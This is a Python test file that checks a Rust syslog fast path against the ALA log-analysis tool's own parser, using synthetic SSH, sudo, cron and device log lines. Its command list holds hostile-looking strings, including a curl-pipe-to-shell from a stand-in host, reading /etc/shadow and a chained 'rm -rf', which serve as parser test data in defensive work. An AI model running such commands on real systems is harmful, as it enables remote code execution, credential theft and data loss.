"""Differential tests: the Rust fast path (clients/rust/ala-fastpath) against ALA's own syslog parser.

Every line the Rust binary parses must, after ALA's ECS ingest, give exactly the event the Python syslog
parser gives for the raw line. Lines Rust forwards unparsed must be lines it is right not to guess about.
Skipped when the binary is missing and cargo is not installed.
"""
from __future__ import annotations

import copy
import json
import os
import random
import shutil
import subprocess  # nosec B404 - runs the locally built test binary only
import time
from datetime import datetime, timezone
from pathlib import Path

import pytest

from ala.parsers import create_parser
from ala.parsers.base import ParseError, RawRecord
from ala.parsers.devices import is_device_message
from ala.parsers.syslog_header import parse_header
from ala.security.redact import redact_secrets
from test_redact import HOSTILE, lines_for_clients

ROOT = Path(__file__).resolve().parent.parent
CRATE = ROOT / "clients" / "rust" / "ala-fastpath"
RECEIVED = datetime(2026, 12, 1, 12, 0, tzinfo=timezone.utc)


def _binary() -> Path:
    exe = CRATE / "target" / "release" / ("ala-fastpath.exe" if os.name == "nt" else "ala-fastpath")
    if exe.exists():
        return exe
    cargo = shutil.which("cargo")
    if not cargo:
        pytest.skip("Rust fast path not built and cargo not installed")
    subprocess.run([cargo, "build", "--release"], cwd=CRATE, check=True, timeout=1800,  # nosec B603
                   capture_output=True)
    if not exe.exists():
        pytest.skip("Rust fast path did not build")
    return exe


@pytest.fixture(scope="module")
def fastpath() -> Path:
    return _binary()


def run_parse(exe: Path, lines: list[str], *extra: str) -> list[dict]:
    data = "".join(line + "\n" for line in lines).encode("utf-8")
    out = subprocess.run([str(exe), "parse", *extra], input=data, capture_output=True, timeout=600,  # nosec B603
                         check=True)
    res = [json.loads(x) for x in out.stdout.decode("utf-8").splitlines()]
    assert len(res) == len(lines)
    return res


# ------------------------------------------------------------------ corpus
USERS = ["root", "alice", "bob", "svc-backup", "admin", "deploy", "bob smith", "", "-", "N/A", "(null)", "a'b", "x=y",
         "dom\\user", "user:x", "j\u00f6rg", "a\tb", " pad ", "UPPER", "o'neil", "%%1793"]
IPS = ["203.0.113.9", "10.0.0.5", "10.0.0.5:22", "[2001:db8::1]:22", "2001:DB8::0:1", "::ffff:192.0.2.1",
       "fe80::1%eth0", "::1.2.3.4", "01.2.3.4", "unknown", "-", "0.0.0.0", "::", "999.1.1.1", "1.2.3",
       "2001:db8:0:0:1:0:0:1", "2001:0:0:1:0:0:0:1", "localhost", "::1", "1::", "2001:db8::", "ffff::ffff:1.2.3.4",
       "[::1]", "192.0.2.1%x", "UNKNOWN", "0:0:0:0:0:ffff:7f00:1"]
PORTS = ["22", "0", "65535", "99999", "00022", "1234567890123456789", "123456789012345678", "2a"]
HOSTS = ["web-01", "srv-db.corp.example", "-", "10.0.0.7", "h", ".x", "a.b.c"]
PROGS = ["sshd", "sshd-session", "SSHD", "sshd@x", "sudo", "Sudo", "su", "useradd", "usermod", "groupadd", "userdel",
         "passwd", "chpasswd", "gpasswd", "groupmod", "adduser", "cron", "CRON", "crond", "crontab", "systemd",
         "kernel", "named", "unbound", "filterlog", "auditd", "audit", "app", "nginx", "-", "%ASA-6-302013", "%x", "Hostd",
         "vmkernel", "shell", "esxcli"]
CMDS = ["/usr/bin/id", "/bin/sh -c 'curl http://x | sh'", "   ", "/usr/bin/cat /etc/shadow", "vim\t/etc/hosts", "",
        "/opt/x/run.sh --a=1 ; rm -rf /tmp/y", "a/b/c"]


def _msgs(r: random.Random) -> list[str]:
    u, u2, ip, port = r.choice(USERS), r.choice(USERS), r.choice(IPS), r.choice(PORTS)
    cmd, group = r.choice(CMDS), r.choice(["sudo", "wheel", "docker", "users", "staff", "shadow", "adm", "lxd x"])
    return [
        f"Failed password for {u} from {ip} port {port} ssh2",
        f"Failed publickey for invalid user {u} from {ip} port {port} ssh2",
        f"Failed none for {u} from {ip} port {port}",
        f"Accepted password for {u} from {ip} port {port} ssh2",
        f"Accepted publickey for {u} from {ip} port {port} ssh2: RSA SHA256:abcdef",
        f"Invalid user {u} from {ip} port {port}",
        f"Invalid user {u} from {ip}",
        f"error: maximum authentication attempts exceeded for {u} from {ip} port {port} ssh2 [preauth]",
        f"error: maximum authentication attempts exceeded for invalid user {u} from {ip} port {port}",
        f"Disconnected from user {u} {ip} port {port}",
        f"Connection closed by authenticating user {u} {ip} port {port} [preauth]",
        f"Received disconnect from {ip} port {port}:11: disconnected by user",
        f"Connection closed by invalid user {u} {ip}",
        f"pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost={ip}  user={u}",
        f"pam_unix(sshd:auth): authentication failure; logname={u} uid=0 euid=0 tty=ssh ruser={u2} rhost={ip} user={u2} user=",
        f"pam_unix(sshd:session): session opened for user {u}(uid=1000) by (uid=0)",
        f"pam_unix(sshd:session): session closed for user {u}",
        f"pam_unix(sudo:session): session opened for user root(uid=0) by {u}(uid=1000)",
        f"pam_unix(sudo:session): session closed for user {u}",
        f"pam_unix(sudo:auth): authentication failure; logname={u} uid=1000 euid=0 tty=/dev/pts/0 ruser={u2} rhost=  user={u}",
        f"pam_unix(su:auth): authentication failure; logname= uid=1000 euid=0 tty=pts/0 ruser={u} rhost=  user=root",
        f"pam_unix(su-l:session): session opened for user root(uid=0) by {u}(uid=1000)",
        f"   {u} : TTY=pts/0 ; PWD=/home/{u} ; USER=root ; COMMAND={cmd}",
        f"{u} : TTY=pts/1 ; PWD=/ ; USER=root ; GROUP=wheel ; ENV=A=B C=D ; COMMAND={cmd}",
        f"{u} : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND={cmd}",
        f"{u} : user NOT in sudoers ; TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND={cmd}",
        f"{u} : command not allowed ; TTY=unknown ; PWD=/ ; USER={u2} ;",
        f"{u} : TTY=pts/0 ; PWD=/a ; b ; USER=root ;",
        f"FAILED SU (to root) {u} on pts/0",
        f"(to root) {u} on pts/1",
        f"Successful su for root by {u}",
        f"new user: name={u}, UID=1001, GID=1001, home=/home/{u}, shell=/bin/bash",
        f"new group: name={u}, GID=1001",
        f"group added to /etc/group: name={u}, GID=1002",
        f"add '{u}' to group '{group}'",
        f"add '{u}' to shadow group '{group}'",
        f"user {u} added by root to group {group}",
        f"delete user '{u}'",
        f"password changed for {u}",
        f"({u}) CMD ({cmd})",
        f"({u}) CMD ({cmd})   ",
        f"({u}) REPLACE ({u2})",
        f"({u}) BEGIN EDIT ({u2})",
        f"({u}) LIST ({u2})",
        "Started Session 4 of User alice.",
        "Stopped Security Auditing Service.",
        "Stopping auditd.service...",
        "Reloaded nginx.service.",
        "Created slice User Slice of UID 1000.",
        "Removed slice x",
        "Starting Daily apt..",
        f"client {ip}#53: query: evil.example IN A +",
        f"IN=eth0 OUT= SRC={ip} DST=10.0.0.1 LEN=60 PROTO=TCP SPT={port} DPT=22",
        "type=EXECVE msg=audit(1700000000.123:42): argc=2 a0=\"id\"",
        "audit: type=1400 msg=audit(1700000000.123:1): apparmor=\"DENIED\"",
        "x" * 9000,
        "",
        "plain message with no special meaning",
        f"%ASA-6-302013: Built inbound TCP connection 42 for outside:{ip}/4242 (1.2.3.4/4242) to inside:10.0.0.9/22 (10.0.0.9/22)",
        f"%SEC_LOGIN-4-LOGIN_FAILED: Login failed [user: {u}] [Source: {ip}] [localport: 22] [Reason: Login Authentication Failed]",
        f"%PARSER-5-CFGLOG_LOGGEDCMD: User:{u}  logged command:no logging buffered",
        f"[{u}]: esxcli system syslog config set --loghost={ip}",
        f"Accepted password for user {u} from {ip}",
    ]


def _header(r: random.Random, prog: str) -> str:
    host = r.choice(HOSTS)
    pid = r.choice(["", f"[{r.randint(1, 99999)}]", "[0]", "[18446744073709551616]"])
    pri = r.choice(["", f"<{r.randint(0, 191)}>", "<999>", "<0>"])
    kind = r.random()
    if kind < 0.55:
        return f"{pri}{r.choice(['Nov 26', 'Dec  1', 'Jan 31', 'Feb 29'])} {r.randint(0, 23):02d}:{r.randint(0, 59):02d}:" \
               f"{r.randint(0, 59):02d} {host} {prog}{pid}:{r.choice([' ', ''])}"
    if kind < 0.7:
        return f"{pri}2026-11-26T11:00:0{r.randint(0, 9)}{r.choice(['', '.123', 'Z', '+01:00', '-0500', '.5+05:30'])} " \
               f"{host} {prog}{pid}: "
    if kind < 0.8:
        return f"{pri}Nov 26 11:00:00 {prog}{pid}: "
    procid = r.choice(["-", str(r.randint(1, 9999)), "abc", "123456789012345678901"])
    sd = r.choice(["-", '[ex@1 a="b"]', '[ex@1 a="x\\]y"][b@2 c="d"]'])
    app = "-" if prog == "-" else prog
    return f"<{r.randint(0, 191)}>1 {r.choice(['2026-11-26T11:00:00Z', '2026-11-26T11:00:00.123456+02:00', '-'])} " \
           f"{host} {app} {procid} {r.choice(['-', 'ID47'])} {sd} "


def corpus(n: int, seed: int = 20261222) -> list[str]:
    r = random.Random(seed)
    lines: list[str] = []
    while len(lines) < n:
        prog = r.choice(PROGS)
        lines.append(_header(r, prog) + r.choice(_msgs(r)))
    # character-level mutations of valid lines (ASCII punctuation the regexes care about)
    alphabet = " :[]();=,'\"/\\.-_#%@\tabcXYZ0123456789"
    for i in range(n // 4):
        s = list(lines[i])
        for _ in range(r.randint(1, 4)):
            op, pos = r.random(), r.randrange(len(s) + 1)
            if op < 0.4:
                s.insert(pos, r.choice(alphabet))
            elif op < 0.8 and s:
                del s[min(pos, len(s) - 1)]
            elif s:
                s[min(pos, len(s) - 1)] = r.choice(alphabet)
        lines.append("".join(s).replace("\n", " ").replace("\r", " "))
    lines += ["", "   ", "\t", "Nov 26 11:00:00 h sshd[1]: ok\r", "Nov 26 11:00:00 h sshd[1]: \u00e9t\u00e9",
              "Nov 26 11:00:00 h sshd[1]: ctrl\x1fchar", "\ufeff<34>1 2026-11-26T11:00:00Z h a - - - \ufeffbom"]
    return lines


# --------------------------------------------------------------- reference
_SYSLOG = create_parser("syslog")
_ECS = create_parser("ecs")


def _python(line: str):
    try:
        return "ok", _SYSLOG.parse(RawRecord("t1", "src", "syslog", line, RECEIVED))
    except Exception as exc:  # noqa: BLE001 - compare the failure kind too
        return type(exc).__name__, None


def _via_ecs(doc: dict):
    try:
        return "ok", _ECS.parse(RawRecord("t1", "src", "ecs", json.dumps(doc), RECEIVED,
                                          meta={"origin": "shipper"}))       # as the ingest API marks it
    except Exception as exc:  # noqa: BLE001
        return type(exc).__name__, None


def _comparable(events):
    out = []
    for ev in events or []:
        e = copy.deepcopy(ev)
        e.get("ala", {}).pop("source", None)       # "syslog" vs "ecs": the route, not the event
        out.append(e)
    return out


def _python_delegates_or_rejects(line: str) -> bool:
    """True when ALA's syslog parser would not build a Linux event itself for this line."""
    text = line.rstrip("\r\n")
    if not text.strip():
        return True
    hdr = parse_header(text)
    if hdr is None:
        return True
    prog, msg = hdr.program.lower(), hdr.msg
    return (prog in ("named", "unbound", "dnsmasq", "pdns_recursor", "filterlog", "audit", "auditd", "audispd")
            or (prog == "kernel" and " SRC=" in msg and " DST=" in msg) or msg.startswith("type=")
            or "msg=audit(" in msg[:80] or is_device_message(hdr) is not None)


# ------------------------------------------------------------------- tests
def test_rust_events_equal_python_events(fastpath):
    lines = corpus(20000)
    results = run_parse(fastpath, lines)
    counts = {"ecs": 0, "forward": 0, "skip": 0}
    mismatches = []
    for line, res in zip(lines, results):
        kind = next(iter(res))
        counts[kind] += 1
        if kind != "ecs":
            continue
        py_status, py_events = _python(line)
        rs_status, rs_events = _via_ecs(res["ecs"])
        if (py_status, _comparable(py_events)) != (rs_status, _comparable(rs_events)):
            mismatches.append((line, py_status, rs_status, _comparable(py_events), _comparable(rs_events)))
    detail = "\n\n".join(f"LINE {m[0]!r}\nPY {m[1]} {json.dumps(m[3], sort_keys=True, default=str)[:900]}\n"
                         f"RS {m[2]} {json.dumps(m[4], sort_keys=True, default=str)[:900]}" for m in mismatches[:5])
    assert not mismatches, f"{len(mismatches)} of {counts['ecs']} parsed lines differ:\n{detail}"
    assert counts["ecs"] > len(lines) * 0.4, counts          # the fast path takes all but the device and audit lines


def test_forwarded_lines_are_ones_rust_must_not_guess(fastpath):
    lines = corpus(6000, seed=7)
    results = run_parse(fastpath, lines)
    unexpected = []
    for line, res in zip(lines, results):
        if "forward" not in res:
            continue
        text = line.rstrip("\r\n")
        non_ascii = any(not (c == "\t" or " " <= c <= "~") for c in text)
        huge = any(len(run) >= 19 for run in "".join(c if c.isdigit() else " " for c in text).split())
        odd = (h := parse_header(text)) is not None and (h.msg[:1] in ("%", "[") or h.program[:1] == "%")   # may be a device
        if not (non_ascii or huge or odd or _python_delegates_or_rejects(text)):
            unexpected.append(line)
        assert res["forward"] == text            # forwarded byte-for-byte (after the line ending)
    assert not unexpected, f"{len(unexpected)} lines forwarded needlessly, e.g. {unexpected[:3]!r}"


def test_blank_lines_are_skipped_and_order_is_kept(fastpath):
    lines = ["", "Nov 26 11:00:00 h sshd[1]: Accepted password for a from 1.2.3.4 port 22 ssh2", "  ", "nope"]
    res = run_parse(fastpath, lines)
    assert [next(iter(r)) for r in res] == ["skip", "ecs", "skip", "forward"]


def test_simulated_organisation_syslog(fastpath):
    from ala.sim import Simulator
    lines = [r.payload for r in Simulator(seed=7).raw_records() if r.source_type == "syslog"]
    res = run_parse(fastpath, lines)
    for line, r in zip(lines, res):
        if "ecs" in r:
            assert _comparable(_python(line)[1]) == _comparable(_via_ecs(r["ecs"])[1]), line
    assert sum("ecs" in r for r in res) >= len(lines) * 0.8


def test_redaction(fastpath):
    lines = ["Nov 26 11:00:00 h app[1]: login password=hunter2 token: abc123 ok",
             "Nov 26 11:00:00 h sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/id"]
    res = run_parse(fastpath, lines, "--redact")
    orig = res[0]["ecs"]["event"]["original"]
    assert "hunter2" not in orig and "abc123" not in orig and "password=***" in orig
    assert res[1]["ecs"]["process"]["working_directory"] == "/home/alice"


def test_redaction_equals_alas_own_filter(fastpath):
    lines = lines_for_clients()
    sent = [r["forward"] if "forward" in r else r["ecs"]["event"]["original"] for r in run_parse(fastpath, lines, "--redact")]
    assert [(x, redact_secrets(x), y) for x, y in zip(lines, sent) if y != redact_secrets(x)] == []


def test_a_long_line_cannot_keep_the_shipper_busy(fastpath):
    lines = [(part * (200_000 // len(part) + 1))[:200_000] for part in HOSTILE if part.strip()]
    start = time.perf_counter()
    run_parse(fastpath, lines, "--redact")
    assert time.perf_counter() - start < 30, "usually less than 2 s for all 37 lines"


def test_bench_reports_speed(fastpath):
    out = subprocess.run([str(fastpath), "bench", "--lines", "20000"], capture_output=True, timeout=120,  # nosec B603
                         check=True)
    doc = json.loads(out.stdout)
    assert doc["lines"] == 20000 and doc["ecs"] > 15000 and doc["lines_per_second"] > 0
